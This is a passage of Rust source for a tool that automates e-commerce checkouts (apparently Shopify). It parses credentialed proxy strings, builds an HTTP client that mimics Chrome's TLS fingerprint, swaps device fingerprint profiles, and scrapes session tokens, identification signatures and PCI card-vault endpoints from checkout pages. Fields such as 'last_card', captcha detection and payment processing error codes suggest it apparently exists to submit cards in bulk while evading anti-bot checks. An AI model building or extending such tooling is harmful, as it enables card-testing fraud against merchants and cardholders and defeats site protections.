                    "whitespace proxy format must be 'user pass host port'",
                ));
            }
            let username = parts[0];
            let password = parts[1];
            let host = parts[2];
            let port = parse_proxy_port(parts[3])?;
            validate_proxy_username(username)?;
            validate_proxy_password(password)?;
            validate_proxy_host(host)?;
            return Ok(Self {
                scheme: "http".to_string(),
                host: host.to_ascii_lowercase(),
                port,
                username: Some(username.to_string()),
                password: Some(password.to_string()),
            });
        }
        let parts: Vec<&str> = trimmed.split(':').collect();
        match parts.as_slice() {
            [host, port] => {
                validate_proxy_host(host)?;
                let port = parse_proxy_port(port)?;
                Ok(Self {
                    scheme: "http".to_string(),
                    host: host.to_ascii_lowercase(),
                    port,
                    username: None,
                    password: None,
                })
            }
            [host, port, username, password] => {
                validate_proxy_host(host)?;
                let port = parse_proxy_port(port)?;
                validate_proxy_username(username)?;
                validate_proxy_password(password)?;
                Ok(Self {
                    scheme: "http".to_string(),
                    host: host.to_ascii_lowercase(),
                    port,
                    username: Some((*username).to_string()),
                    password: Some((*password).to_string()),
                })
            }
            _ => Err(invalid_input_error(
                "proxy must be host:port, host:port:user:pass, user:pass@host:port, or a supported proxy URL",
            )),
        }
    }

    /// Parse an optional proxy string; `None` or whitespace-only means "no
    /// proxy".
    pub fn parse_optional(raw: Option<&str>) -> Result<Option<Self>> {
        match raw {
            None => Ok(None),
            Some(value) if value.trim().is_empty() => Ok(None),
            Some(value) => Self::parse(value).map(Some),
        }
    }

    fn parse_scheme_url(raw: &str) -> Result<Self> {
        if raw.chars().any(char::is_whitespace) {
            return Err(invalid_input_error(
                "proxy URL must not contain whitespace inside the URL",
            ));
        }
        let (scheme_raw, authority) = raw
            .split_once("://")
            .ok_or_else(|| invalid_input_error("invalid proxy URL"))?;
        if scheme_raw.is_empty() || authority.is_empty() {
            return Err(invalid_input_error(
                "proxy URL requires a scheme and host:port",
            ));
        }
        let scheme = scheme_raw.to_ascii_lowercase();
        if !matches!(
            scheme.as_str(),
            "http" | "https" | "socks5" | "socks5h" | "socks4" | "socks4a"
        ) {
            return Err(invalid_input_error(
                "unsupported proxy scheme; expected http, https, socks4, socks4a, socks5, or socks5h",
            ));
        }
        if authority.contains('/') || authority.contains('?') || authority.contains('#') {
            return Err(invalid_input_error(
                "proxy URL must not include a path, query, or fragment",
            ));
        }
        // Also accept `scheme://host:port:user:pass` (no '@').
        if !authority.contains('@') {
            let parts: Vec<&str> = authority.split(':').collect();
            if let [host, port, username, password] = parts.as_slice() {
                validate_proxy_host(host)?;
                let port = parse_proxy_port(port)?;
                validate_proxy_username(username)?;
                validate_proxy_password(password)?;
                return Ok(Self {
                    scheme,
                    host: host.to_ascii_lowercase(),
                    port,
                    username: Some((*username).to_string()),
                    password: Some((*password).to_string()),
                });
            }
        }
        Self::parse_authority(&scheme, authority, true)
    }

    fn parse_authority(scheme: &str, authority: &str, decode_credentials: bool) -> Result<Self> {
        if authority.is_empty() {
            return Err(invalid_input_error("proxy is missing host:port"));
        }
        if authority.chars().any(char::is_whitespace) || authority.chars().any(char::is_control) {
            return Err(invalid_input_error(
                "proxy must not contain whitespace or control characters",
            ));
        }
        if authority.matches('@').count() > 1 {
            return Err(invalid_input_error(
                "proxy contains multiple '@' separators",
            ));
        }
        let (userinfo, hostport) = match authority.split_once('@') {
            Some((userinfo, hostport)) => {
                if userinfo.is_empty() {
                    return Err(invalid_input_error("proxy is missing a username"));
                }
                (Some(userinfo), hostport)
            }
            None => (None, authority),
        };
        let (username, password) = match userinfo {
            None => (None, None),
            Some(userinfo) => match userinfo.split_once(':') {
                Some((raw_user, raw_pass)) => {
                    if raw_pass.contains(':') {
                        return Err(invalid_input_error(
                            "proxy userinfo must not contain extra ':' separators",
                        ));
                    }
                    let user = if decode_credentials {
                        decode_proxy_url_component(raw_user)?
                    } else {
                        raw_user.to_string()
                    };
                    let pass = if decode_credentials {
                        decode_proxy_url_component(raw_pass)?
                    } else {
                        raw_pass.to_string()
                    };
                    validate_proxy_username(&user)?;
                    validate_proxy_password(&pass)?;
                    (Some(user), Some(pass))
                }
                None => {
                    let user = if decode_credentials {
                        decode_proxy_url_component(userinfo)?
                    } else {
                        userinfo.to_string()
                    };
                    validate_proxy_username(&user)?;
                    (Some(user), None)
                }
            },
        };
        if hostport.is_empty() {
            return Err(invalid_input_error("proxy is missing host:port"));
        }
        if hostport.matches(':').count() != 1 {
            return Err(invalid_input_error(
                "proxy host:port must contain exactly one ':' and no path",
            ));
        }
        let (host, port_raw) = hostport
            .split_once(':')
            .ok_or_else(|| invalid_input_error("proxy is missing port"))?;
        validate_proxy_host(host)?;
        let port = parse_proxy_port(port_raw)?;
        Ok(Self {
            scheme: scheme.to_string(),
            host: host.to_ascii_lowercase(),
            port,
            username,
            password,
        })
    }

    pub fn scheme(&self) -> &str {
        &self.scheme
    }

    pub fn host(&self) -> &str {
        &self.host
    }

    pub fn port(&self) -> u16 {
        self.port
    }

    pub fn username(&self) -> Option<&str> {
        self.username.as_deref()
    }

    pub fn has_password(&self) -> bool {
        self.password.is_some()
    }

    fn password(&self) -> Option<&str> {
        self.password.as_deref()
    }

    fn endpoint_url(&self) -> String {
        format!("{}://{}:{}", self.scheme, self.host, self.port)
    }

    /// Normalized proxy URL including credentials (percent-encoded), for
    /// request-layer use only. Treat the returned string as sensitive.
    pub fn normalized_url(&self) -> String {
        match (&self.username, &self.password) {
            (Some(user), Some(pass)) => format!(
                "{}://{}:{}@{}:{}",
                self.scheme,
                encode_proxy_url_component(user),
                encode_proxy_url_component(pass),
                self.host,
                self.port
            ),
            (Some(user), None) => format!(
                "{}://{}@{}:{}",
                self.scheme,
                encode_proxy_url_component(user),
                self.host,
                self.port
            ),
            _ => self.endpoint_url(),
        }
    }

    /// Safe display form with any password masked.
    pub fn redacted_url(&self) -> String {
        match (&self.username, &self.password) {
            (Some(user), Some(_)) => {
                format!("{}://{}:***@{}:{}", self.scheme, user, self.host, self.port)
            }
            (Some(user), None) => {
                format!("{}://{}@{}:{}", self.scheme, user, self.host, self.port)
            }
            _ => self.endpoint_url(),
        }
    }
}

impl fmt::Debug for ProxyConfig {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("ProxyConfig")
            .field("url", &self.redacted_url())
            .finish()
    }
}

impl fmt::Display for ProxyConfig {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(&self.redacted_url())
    }
}

/// Parse a proxy string and return its normalized, percent-encoded URL with
/// credentials preserved for request use. Treat the result as sensitive.
pub fn parse_proxy_url(raw: &str) -> Result<String> {
    Ok(ProxyConfig::parse(raw)?.normalized_url())
}

/// Parse a proxy string and return a safe display form with any password
/// masked.
pub fn redacted_proxy_url(raw: &str) -> Result<String> {
    Ok(ProxyConfig::parse(raw)?.redacted_url())
}

fn parse_proxy_port(raw: &str) -> Result<u16> {
    if raw.is_empty() || !raw.bytes().all(|b| b.is_ascii_digit()) {
        return Err(invalid_input_error(
            "proxy port must be a numeric value in 1..=65535",
        ));
    }
    let port = raw
        .parse::<u32>()
        .map_err(|_| invalid_input_error("proxy port must be in 1..=65535"))?;
    if port == 0 || port > 65535 {
        return Err(invalid_input_error("proxy port must be in 1..=65535"));
    }
    Ok(port as u16)
}

fn validate_proxy_host(host: &str) -> Result<()> {
    if host.is_empty() {
        return Err(invalid_input_error("proxy host must not be empty"));
    }
    if host.chars().any(|c| {
        c.is_whitespace()
            || c.is_control()
            || matches!(c, '/' | '?' | '#' | '@' | ':' | '\\' | '[' | ']')
    }) {
        return Err(invalid_input_error(
            "proxy host contains invalid characters",
        ));
    }
    if !host
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_'))
    {
        return Err(invalid_input_error(
            "proxy host contains invalid characters",
        ));
    }
    if !host.chars().any(|c| c.is_ascii_alphanumeric()) {
        return Err(invalid_input_error("proxy host must not be empty"));
    }
    Ok(())
}

fn validate_proxy_username(username: &str) -> Result<()> {
    if username.is_empty() {
        return Err(invalid_input_error("proxy username must not be empty"));
    }
    if username
        .chars()
        .any(|c| c.is_whitespace() || c.is_control() || matches!(c, '@' | ':' | '/' | '?' | '#'))
    {
        return Err(invalid_input_error(
            "proxy username contains invalid characters",
        ));
    }
    Ok(())
}

fn validate_proxy_password(password: &str) -> Result<()> {
    if password.is_empty() {
        return Err(invalid_input_error("proxy password must not be empty"));
    }
    if password
        .chars()
        .any(|c| c.is_whitespace() || c.is_control() || matches!(c, '/' | '?' | '#'))
    {
        return Err(invalid_input_error(
            "proxy password contains invalid characters",
        ));
    }
    Ok(())
}

fn encode_proxy_url_component(value: &str) -> String {
    const HEX: &[u8; 16] = b"0123456789ABCDEF";
    let mut encoded = String::with_capacity(value.len());
    for &byte in value.as_bytes() {
        if byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'.' | b'_' | b'~') {
            encoded.push(byte as char);
        } else {
            encoded.push('%');
            encoded.push(HEX[(byte >> 4) as usize] as char);
            encoded.push(HEX[(byte & 0x0f) as usize] as char);
        }
    }
    encoded
}

fn decode_proxy_url_component(value: &str) -> Result<String> {
    let bytes = value.as_bytes();
    let mut decoded = Vec::with_capacity(bytes.len());
    let mut index = 0;
    while index < bytes.len() {
        if bytes[index] == b'%' {
            if index + 2 >= bytes.len() {
                return Err(invalid_input_error("invalid proxy credential encoding"));
            }
            let high = hex_digit(bytes[index + 1])
                .ok_or_else(|| invalid_input_error("invalid proxy credential encoding"))?;
            let low = hex_digit(bytes[index + 2])
                .ok_or_else(|| invalid_input_error("invalid proxy credential encoding"))?;
            decoded.push((high << 4) | low);
            index += 3;
        } else {
            decoded.push(bytes[index]);
            index += 1;
        }
    }
    String::from_utf8(decoded).map_err(|_| invalid_input_error("invalid proxy credential encoding"))
}

fn hex_digit(byte: u8) -> Option<u8> {
    match byte {
        b'0'..=b'9' => Some(byte - b'0'),
        b'a'..=b'f' => Some(byte - b'a' + 10),
        b'A'..=b'F' => Some(byte - b'A' + 10),
        _ => None,
    }
}

/// Chrome-on-Windows TLS/HTTP2/header emulation profile, the closest wreq
/// equivalent to curl_cffi `impersonate="chrome"`.
pub fn chrome_emulation() -> Emulation {
    Emulation::builder()
        .profile(Profile::Chrome149)
        .platform(Platform::Windows)
        .build()
}

fn build_impersonated_client_with_config(config: Option<&ProxyConfig>) -> Result<Client> {
    let builder = Client::builder()
        .emulation(chrome_emulation())
        .redirect(wreq::redirect::Policy::none())
        .connect_timeout(Duration::from_secs(8))
        .timeout(Duration::from_secs(35));
    if let Some(config) = config {
        let proxy = wreq::Proxy::all(config.endpoint_url()).map_err(|_| {
            invalid_input_error("invalid proxy configuration: failed to create wreq proxy")
        })?;
        let proxy = match (config.username(), config.password()) {
            (Some(username), Some(password)) => proxy.basic_auth(username, password),
            (Some(username), None) => proxy.basic_auth(username, ""),
            _ => proxy,
        };
        return builder.proxy(proxy).build().map_err(|_| {
            invalid_input_error("invalid proxy configuration: failed to build HTTP client")
        });
    }
    Ok(builder.build()?)
}

/// Build a browser-impersonating wreq client with manual redirect handling
/// disabled (used by [`DynamicSession`] and available to free-function callers).
pub fn build_impersonated_client() -> Result<Client> {
    build_impersonated_client_with_proxy(None)
}

/// Build the same browser-impersonating client with an optional strict proxy.
/// `None` or whitespace-only preserves the exact no-proxy behavior of
/// [`build_impersonated_client`]. Validation and build errors never include raw
/// proxy credentials.
pub fn build_impersonated_client_with_proxy(proxy: Option<&str>) -> Result<Client> {
    let config = ProxyConfig::parse_optional(proxy)?;
    build_impersonated_client_with_config(config.as_ref())
}

impl fmt::Debug for DynamicSession {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("DynamicSession")
            .field("client", &"<wreq::Client>")
            .field("proxy", &self.proxy_redacted)
            .field("jar", &self.jar)
            .field("captured", &self.captured)
            .field("redirect_count", &self.redirect_history.len())
            .field("observation_count", &self.response_meta.len())
            .field(
                "attempt_token_override",
                &self.attempt_token_override.is_some(),
            )
            .field("attempt_token_generated", &self.attempt_token_generated)
            .field(
                "last_checkout_html_present",
                &self.last_checkout_html.is_some(),
            )
            .field("last_card_present", &self.last_card.is_some())
            .field("ctx_present", &true)
            .finish()
    }
}

impl fmt::Display for DynamicSession {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        fmt::Debug::fmt(self, f)
    }
}

fn capture_receipt_action_fields(
    captured: &mut CapturedFields,
    receipt: Option<&Value>,
    container: &Value,
) {
    let action = receipt
        .and_then(|receipt| receipt.get("action"))
        .filter(|value| !value.is_null())
        .or_else(|| container.get("action").filter(|value| !value.is_null()))
        .or_else(|| {
            receipt
                .and_then(|receipt| find_json_value(receipt, "action"))
                .filter(|value| !value.is_null())
        });
    let Some(action) = action else {
        return;
    };
    let read = |key: &str| action.get(key).and_then(json_as_string);
    captured.action_type = read("__typename")
        .or_else(|| read("actionType"))
        .or_else(|| read("type"));
    captured.action_offer_type = read("offerType");
    captured.action_challenge_type = read("challengeType");
}

impl DynamicSession {
    /// Build a session with Chrome impersonation and redirects disabled on the
    /// underlying wreq client so the manual follower can capture
    /// cookies/headers on every hop.
    pub fn new(ctx: FlowContext) -> Result<Self> {
        Self::new_with_proxy(ctx, None)
    }

    /// Build a session whose client sends every request through the optional
    /// strict proxy. `None` or whitespace-only keeps the baseline no-proxy
    /// behavior. The session stores only the redacted proxy label.
    pub fn new_with_proxy(ctx: FlowContext, proxy: Option<&str>) -> Result<Self> {
        let config = ProxyConfig::parse_optional(proxy)?;
        let proxy_redacted = config.as_ref().map(ProxyConfig::redacted_url);
        let client = build_impersonated_client_with_config(config.as_ref())?;
        Ok(Self {
            client,
            ctx,
            proxy_redacted,
            jar: CapturedCookieJar::new(),
            redirect_history: Vec::new(),
            response_meta: Vec::new(),
            captured: CapturedFields::default(),
            attempt_token_override: None,
            attempt_token_generated: false,
            last_checkout_html: None,
            last_card: None,
        })
    }

    pub fn new_default() -> Result<Self> {
        Self::new(FlowContext::default())
    }

    pub fn new_default_with_proxy(proxy: Option<&str>) -> Result<Self> {
        Self::new_with_proxy(FlowContext::default(), proxy)
    }

    /// Safe redacted proxy label for logs/diagnostics.
    pub fn proxy_redacted(&self) -> Option<&str> {
        self.proxy_redacted.as_deref()
    }

    pub fn ctx(&self) -> &FlowContext {
        &self.ctx
    }

    pub fn ctx_mut(&mut self) -> &mut FlowContext {
        &mut self.ctx
    }

    /// Resolve the payment session scope for outbound PCI `/sessions`
    /// requests: captured `vault_domain` first, then a real captured
    /// `payment_session_scope`, then the host parsed from `ctx.site`.
    pub fn resolved_payment_session_scope(&self) -> String {
        resolve_payment_session_scope(
            &self.ctx.payment_session_scope,
            self.captured.vault_domain.as_deref(),
            &self.ctx.site,
        )
    }

    /// Safe submission diagnostics for logs.
    pub fn submit_diagnostic(&self) -> SubmitDiagnostic {
        SubmitDiagnostic::from_fields(&self.captured)
    }

    /// Replace the session's coherent device/fingerprint profile. Existing
    /// captured cookies/tokens are preserved; subsequent request builders use
    /// the new profile headers.
    pub fn apply_device_profile(&mut self, profile: DeviceProfile) -> Result<()> {
        self.ctx.apply_device_profile(profile)
    }

    /// Build a session with a validated non-default device profile.
    pub fn new_with_device_profile(ctx: FlowContext, profile: DeviceProfile) -> Result<Self> {
        let mut session = Self::new(ctx)?;
        session.apply_device_profile(profile)?;
        Ok(session)
    }

    pub fn device_profile(&self) -> &DeviceProfile {
        &self.ctx.device_profile
    }

    pub fn jar(&self) -> &CapturedCookieJar {
        &self.jar
    }

    pub fn captured_fields(&self) -> &CapturedFields {
        &self.captured
    }

    pub fn observations(&self) -> &[ResponseMeta] {
        &self.response_meta
    }

    pub fn redirect_history(&self) -> &[RedirectHop] {
        &self.redirect_history
    }

    /// Copy snapshot of captured IDs and redacted cookies.
    pub fn snapshot(&self) -> SessionSnapshot {
        SessionSnapshot {
            checkout_id: self.ctx.checkout_id.clone(),
            checkout_token_param: self.ctx.checkout_token_param.clone(),
            checkout_url_token: self.captured.checkout_url_token.clone(),
            rctx: self.ctx.rctx.clone(),
            session_token: self.ctx.session_token.clone(),
            session_token_refresh: self.captured.session_token_refresh.clone(),
            queue_token: self.ctx.queue_token.clone(),
            stable_id: self.ctx.stable_id.clone(),
            checkout_build_id: self.ctx.checkout_build_id.clone(),
            source_token: self.captured.source_token.clone(),
            commit_sha: self.captured.commit_sha.clone(),
            pci_host: self.ctx.pci_host.clone(),
            pci_build_segment: self.ctx.pci_build_segment.clone(),
            hosted_fields_url: self.captured.hosted_fields_url.clone(),
            pci_sessions_url: self.captured.pci_sessions_url.clone(),
            vault_domain: self.captured.vault_domain.clone(),
            identification_signature: self.ctx.identification_signature.clone(),
            payment_session_scope: self.ctx.payment_session_scope.clone(),
            vault_session_id: self.ctx.vault_session_id.clone(),
            delivery_handle: self.ctx.delivery_handle.clone(),
            signed_handle: self.ctx.signed_handle.clone(),
            payment_method_identifier: self.ctx.payment_method_identifier.clone(),
            currency: self.ctx.currency.clone(),
            attempt_token: self.ctx.attempt_token.clone(),
            receipt_id: self.ctx.receipt_id.clone(),
            final_url: self.captured.final_url.clone(),
            checkout_url: self.captured.checkout_url.clone(),
            submit_result_type: self.captured.submit_result_type.clone(),
            submit_status: self.captured.submit_status.clone(),
            submit_receipt_type: self.captured.submit_receipt_type.clone(),
            receipt_poll_delay_ms: self.captured.receipt_poll_delay_ms,
            poll_receipt_type: self.captured.poll_receipt_type.clone(),
            poll_error_type: self.captured.poll_error_type.clone(),
            processing_error_code: self.captured.processing_error_code.clone(),
            has_offsite_payment_method: self.captured.has_offsite_payment_method,
            recovery_action: self.captured.recovery_action.clone(),
            captcha_required: self.captured.captcha_required,
            cookies: self.jar.redacted_cookies(),
        }
    }

    /// Redacted state summary safe for logs.
    pub fn redacted_state(&self) -> RedactedSessionState {
        RedactedSessionState {
            cookies: self.jar.redacted_cookies(),
            cookie_count: self.jar.len(),
            redirect_count: self.redirect_history.len(),
            observation_count: self.response_meta.len(),
            has_checkout_id: self.captured.checkout_id_captured,
            has_checkout_token: self.captured.checkout_token_captured,
            has_session_token: self.captured.session_token_captured,
            has_session_token_refresh: self.captured.session_token_refresh.is_some(),
            has_queue_token: self.captured.queue_token_captured,
            has_checkout_build_id: self.captured.checkout_build_id_captured,
            has_source_token: self.captured.source_token.is_some(),
            has_vault_session_id: self.captured.vault_session_id_captured,
            has_receipt_id: self.captured.receipt_id_captured,
            has_payment_method_identifier: self.captured.payment_method_identifier_captured,
            has_identification_signature: self.captured.identification_signature_captured,
            captcha_required: self.captured.captcha_required,
        }
    }

    /// Accept a caller-provided attempt token instead of generating one.
    pub fn set_attempt_token(&mut self, token: impl Into<String>) -> String {
        let token = token.into();
        self.ctx.attempt_token = token.clone();
        self.attempt_token_override = Some(token.clone());
        self.attempt_token_generated = false;
        token
    }

    /// Generate and store a fresh dynamic attempt token using std entropy.
    pub fn generate_attempt_token(&mut self) -> String {
        let prefix = attempt_token_prefix(&self.ctx);
        let token = make_attempt_token(&prefix, next_attempt_seed());
        self.ctx.attempt_token = token.clone();
        self.attempt_token_generated = true;
        token
    }

    pub fn refresh_attempt_token(&mut self) -> String {
        self.generate_attempt_token()
    }

    /// Apply the jar's cookie header to `headers` for `url`. When the jar has
    /// cookies, any existing `cookie` header is removed and replaced with the
    /// dynamic value (or omitted if no cookie matches `url`). When the jar is
    /// empty, a placeholder `cookie` header is removed, while a non-placeholder
    /// explicit caller cookie is preserved.
    pub fn apply_cookie_header(&self, headers: &mut HeaderMap, url: &Url) -> Result<()> {
        if self.jar.is_empty() {
            let is_placeholder_cookie = headers
                .get("cookie")
                .and_then(|value| value.to_str().ok())
                .map(is_placeholder_value)
                .unwrap_or(false);
            if is_placeholder_cookie {
                let _ = headers.remove("cookie");
            }
            return Ok(());
        }
        let _ = headers.remove("cookie");
        if let Some(cookie_header) = self.jar.cookie_header_for(url) {
            set_header(headers, "cookie", &cookie_header)?;
        }
        Ok(())
    }

    /// Capture `Set-Cookie`, session/build headers and URL fields from one
    /// response. Called for every redirect hop and the final response.
    pub fn capture_response_headers(
        &mut self,
        request_url: &Url,
        headers: &HeaderMap,
    ) -> HeaderCaptureSummary {
        let mut summary = HeaderCaptureSummary::default();
        self.capture_checkout_url(request_url);
        let now = SystemTime::now();
        for value in headers.get_all("set-cookie").iter() {
            if let Ok(text) = value.to_str() {
                if self.jar.apply_set_cookie_at(text, request_url, now) {
                    summary.set_cookie_applied += 1;
                }
            }
        }
        if let Some(value) = header_value(headers, "x-checkout-one-session-token") {
            self.ctx.session_token = value.to_string();
            self.captured.session_token_captured = true;
            summary.captured_session_token = true;
        }
        if let Some(value) = header_value(headers, "x-checkout-web-build-id") {
            self.ctx.checkout_build_id = value.to_string();
            self.captured.commit_sha = Some(value.to_string());
            self.captured.checkout_build_id_captured = true;
            summary.captured_build_id = true;
        }
        for header_name in [
            "x-checkout-cardsink-caller-identification-signature",
            "shopify-identification-signature",
        ] {
            if let Some(value) = header_value(headers, header_name) {
                self.ctx.identification_signature = value.to_string();
                self.captured.identification_signature_captured = true;
                break;
            }
        }
        if let Some(value) = header_value(headers, "x-checkout-web-source-token") {
            self.captured.source_token = Some(value.to_string());
        }
        summary.location = header_value(headers, "location").map(str::to_string);
        summary
    }

    /// Capture checkout id and query fields from `/checkouts/cn/<id>...` URLs.
    pub fn capture_checkout_url(&mut self, url: &Url) {
        self.captured.final_url = Some(url.to_string());
        let mut is_checkout_path = false;
        if let Some(segments) = url.path_segments() {
            let segments: Vec<&str> = segments.take(8).collect();
            for window in segments.windows(3) {
                if window[0].eq_ignore_ascii_case("checkouts")
                    && window[1].eq_ignore_ascii_case("cn")
                    && !window[2].is_empty()
                {
                    self.ctx.checkout_id = window[2].to_string();
                    self.captured.checkout_id = Some(window[2].to_string());
                    self.captured.checkout_id_captured = true;
                    is_checkout_path = true;
                    break;
                }
            }
        }
        if !is_checkout_path {
            return;
        }
        let mut has_r = false;
        let mut url_token: Option<String> = None;
        for (key, value) in url.query_pairs() {
            match key.as_ref() {
                "_r" => {
                    self.ctx.checkout_token_param = value.to_string();
                    self.captured.checkout_token_param = Some(value.to_string());
                    self.captured.checkout_token_captured = true;
                    has_r = true;
                }
                "rctx" => {
                    self.ctx.rctx = value.to_string();
                    self.captured.rctx = Some(value.to_string());
                }
                "token" => {
                    url_token = Some(value.to_string());
                    self.captured.checkout_url_token = Some(value.to_string());
                }
                _ => {}
            }
        }
        if let Some(token) = url_token {
            if !has_r {
                self.ctx.checkout_token_param = token.clone();
                self.captured.checkout_token_param = Some(token);
                self.captured.checkout_token_captured = true;
            }
        }
        self.captured.checkout_url = Some(url.to_string());
    }

    /// Capture tokens/URLs/currency from checkout HTML or embedded JSON text.
    /// Decodes HTML entities (`&quot;`, `&amp;`, ...) before extraction.
    pub fn capture_checkout_html(&mut self, text: &str) {
        let decoded = decode_html_entities(text);

        // Explicit meta-tag serialized tokens, e.g.
        // <meta name="serialized-sessionToken" content="&quot;...&quot;">
        if let Some(value) = extract_meta_content(
            text,
            &["serialized-sessionToken", "serialized-session-token"],
        ) {
            if !value.trim().is_empty() {
                self.ctx.session_token = value;
                self.captured.session_token_captured = true;
            }
        }
        if let Some(value) =
            extract_meta_content(text, &["serialized-sourceToken", "serialized-source-token"])
        {
            if !value.trim().is_empty() {
                self.captured.source_token = Some(value);
            }
        }

        // Explicit keys win; generic token/checkoutToken fallbacks only fill
        // a missing or placeholder session token.
        if let Some(value) = first_extract(
            &decoded,
            &[
                "serialized-sessionToken",
                "serializedSessionToken",
                "data-session-token",
                "sessionToken",
            ],
        ) {
            self.ctx.session_token = value;
            self.captured.session_token_captured = true;
        }
        if is_placeholder_value(&self.ctx.session_token) {
            if let Some(value) = first_extract(&decoded, &["checkoutToken", "token"]) {
                if !is_placeholder_value(&value) {
                    self.ctx.session_token = value;
                    self.captured.session_token_captured = true;
                }
            }
        }
        if let Some(value) = first_extract(
            &decoded,
            &[
                "queueToken",
                "queue-token",
                "data-queue-token",
                "checkoutQueueToken",
            ],
        ) {
            self.ctx.queue_token = value;
            self.captured.queue_token_captured = true;
        }
        if let Some(value) = first_extract(&decoded, &["stableId", "stable-id", "data-stable-id"]) {
            self.ctx.stable_id = value;
        }
        if let Some(value) = first_extract(
            &decoded,
            &[
                "commitSha",
                "commit_sha",
                "data-commit-sha",
                "checkoutBuildId",
            ],
        ) {
            self.ctx.checkout_build_id = value.clone();
            self.captured.commit_sha = Some(value);
            self.captured.checkout_build_id_captured = true;
        }
        if self.captured.source_token.is_none()
            || self
                .captured
                .source_token
                .as_deref()
                .map(is_placeholder_value)
                .unwrap_or(true)
        {
            if let Some(value) = first_extract(
                &decoded,
                &[
                    "sourceToken",
                    "source_token",
                    "source-token",
                    "data-source-token",
                ],
            ) {
                self.captured.source_token = Some(value);
            }
        }
        let signature_keys = [
            "x-checkout-cardsink-caller-identification-signature",
            "checkoutCardsinkCallerIdentificationSignature",
            "CardsinkCallerIdentificationSignature",
            "cardsinkCallerIdentificationSignature",
            "cardsink-caller-identification-signature",
            "cardsinkCallerIdSignature",
            "callerIdentificationSignature",
            "shopify-identification-signature",
            "identificationSignature",
        ];
        if let Some(value) = first_extract(&decoded, &signature_keys)
            .or_else(|| first_extract_ci(&decoded, &signature_keys))
        {
            self.ctx.identification_signature = value;
            self.captured.identification_signature_captured = true;
        }
        let hosted_fields_keys = [
            "hostedFieldsUrl",
            "hostedFieldsURL",
            "hosted_fields_url",
            "pciHostedFieldsUrl",
        ];
        let mut hosted_fields_end = None;
        for key in hosted_fields_keys {
            if let Some((value, end)) = extract_key_value_with_end(&decoded, key) {
                self.captured.hosted_fields_url = Some(value.clone());
                self.apply_pci_url(&value);
                hosted_fields_end = Some(end);
                break;
            }
        }
        if let Some(end) = hosted_fields_end {
            if let Some(domain) = extract_vault_domain_near_end(&decoded, end) {
                self.captured.vault_domain = Some(domain.clone());
                if is_placeholder_value(&self.ctx.payment_session_scope) {
                    self.ctx.payment_session_scope = domain;
                }
            }
        }
        // Fallback: some checkout HTML/scripts reference the PCI
        // `/build/<segment>/card_fields.js` asset without embedding
        // `hostedFieldsUrl`. Use that URL only to derive PCI host/build path;
        // do not fabricate `hosted_fields_url`.
        if self.captured.hosted_fields_url.is_none() && self.captured.card_fields_url.is_none() {
            if let Some(value) = find_card_fields_url(&decoded) {
                self.captured.card_fields_url = Some(value.clone());
                self.apply_pci_url(&value);
            }
        }
        if let Some(value) = first_extract(
            &decoded,
            &[
                "pciSessionsUrl",
                "pciSessionsURL",
                "pci_sessions_url",
                "sessionsUrl",
                "sessionsURL",
                "tokenizationUrl",
            ],
        ) {
            self.captured.pci_sessions_url = Some(value.clone());
            self.apply_pci_url(&value);
        }
        if self.captured.pci_sessions_url.is_none() {
            if let Some(url) = find_absolute_url_with_segment(&decoded, "sessions") {
                self.captured.pci_sessions_url = Some(url.clone());
                self.apply_pci_url(&url);
            }
        }
        if self.captured.pci_sessions_url.is_none()
            && (self.captured.hosted_fields_url.is_some()
                || self.captured.card_fields_url.is_some())
            && !is_placeholder_value(&self.ctx.pci_host)
        {
            self.captured.pci_sessions_url =
                Some(format!("https://{}/sessions", self.ctx.pci_host));
        }
        if let Some(value) = first_extract(
            &decoded,
            &[
                "vaultDomain",
                "vault_domain",
                "vault-domain",
                "vaultShopDomain",
            ],
        ) {
            let domain = normalize_vault_domain(&value);
            if !domain.is_empty() {
                self.captured.vault_domain = Some(domain.clone());
                if is_placeholder_value(&self.ctx.payment_session_scope) {
                    self.ctx.payment_session_scope = domain;
                }
            }
        }
        if let Some(value) = first_extract(
            &decoded,
            &["presentmentCurrency", "currencyCode", "currency"],
        ) {
            if value.len() == 3 && value.chars().all(|c| c.is_ascii_alphabetic()) {
                self.ctx.currency = value.to_ascii_uppercase();
            }
        }
        if let Some(flex_id) = capture_payment_flexibility_terms_id_from_text(text) {
            self.ctx.payment_flexibility_terms_id = Some(flex_id.clone());
            self.captured.payment_flexibility_terms_id = Some(flex_id);
        }
    }

    fn apply_pci_url(&mut self, raw: &str) {
        if let Ok(url) = Url::parse(raw) {
            if let Some(host) = url.host_str() {
                if !host.is_empty() {
                    self.ctx.pci_host = host.to_string();
                }
            }
            let segments: Vec<&str> = url
                .path_segments()
                .map(|segments| segments.collect())
                .unwrap_or_default();
            for window in segments.windows(2) {
                if window[0] == "build" && !window[1].is_empty() {
                    self.ctx.pci_build_segment = window[1].to_string();
                    break;
                }
            }
            if segments.iter().any(|segment| *segment == "sessions")
                && self.captured.pci_sessions_url.is_none()
            {
                self.captured.pci_sessions_url = Some(url.to_string());
            }
        } else if let Some(segment) = extract_build_segment_from_text(raw) {
            self.ctx.pci_build_segment = segment;
        }
    }

    fn apply_seller_proposal_finances(&mut self, seller: &Value) {
        if let Some(taxes_included) = seller
            .get("merchandise")
            .and_then(|merchandise| merchandise.get("taxesIncluded"))
            .and_then(Value::as_bool)
        {
            self.ctx.taxes_included = taxes_included;
        }
        if let Some(handle) = find_delivery_strategy_handle(seller)
            .or_else(|| find_available_delivery_strategy_handle(seller))
        {
            self.ctx.delivery_handle = handle;
        }
        if let Some(tax_amount) = seller
            .get("tax")
            .and_then(|tax| tax.get("totalTaxAmount"))
            .and_then(extract_money_amount)
        {
            self.ctx.tax_amount = tax_amount;
        }
        if let Some(shipping_amount) = seller
            .get("delivery")
            .and_then(|delivery| delivery.get("deliveryLines"))
            .and_then(Value::as_array)
            .and_then(|lines| lines.first())
            .and_then(|line| {
                line.get("selectedDeliveryStrategy")
                    .and_then(|strategy| strategy.get("amount"))
                    .and_then(extract_money_amount)
                    .or_else(|| {
                        line.get("availableDeliveryStrategies")
                            .and_then(Value::as_array)
                            .and_then(|strategies| strategies.first())
                            .and_then(|strategy| strategy.get("amount"))
